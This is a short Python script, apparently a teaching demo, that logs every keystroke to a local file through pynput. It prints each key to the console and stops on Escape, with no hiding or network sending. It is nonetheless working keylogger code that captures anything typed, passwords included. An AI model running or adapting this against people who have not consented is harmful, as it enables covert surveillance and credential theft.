from pynput import keyboard
import datetime  

LOG_FILE = "keylog.txt"   
def save_keystroke(key):
 
    with open(LOG_FILE, "a") as log:

        try:
            log.write(key.char)

        except AttributeError:
        
            if key == keyboard.Key.space:
                log.write(" ")             

            elif key == keyboard.Key.enter:
                log.write("\n")             

            elif key == keyboard.Key.backspace:
                log.write("[BACKSPACE]")   

            elif key == keyboard.Key.tab:
                log.write("[TAB]")          

            else:
                log.write(f"[{key}]")

def on_press(key):

    save_keystroke(key)

    try:
        print(f"Key pressed: {key.char}")
    except AttributeError:
        print(f"Special key pressed: {key}")

    if key == keyboard.Key.esc:
        print("\n[INFO] Escape pressed. Stopping keylogger...")
        return False 

def start_keylogger():
    with open(LOG_FILE, "a") as log:
        log.write("\n\n")
        log.write("=" * 50 + "\n")
        log.write(f"  Keylogger Session Started\n")
        log.write(f"  Date & Time : {datetime.datetime.now()}\n")
        log.write("=" * 50 + "\n")

    print("=" * 50)
    print("  Keylogger is RUNNING")
    print(f"  Saving keystrokes to: {LOG_FILE}")
    print("  Press [ESC] to stop.")
    print("=" * 50)

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()   

    print(f"\n[DONE] Keystrokes saved to '{LOG_FILE}'")


if __name__ == "__main__":
    start_keylogger()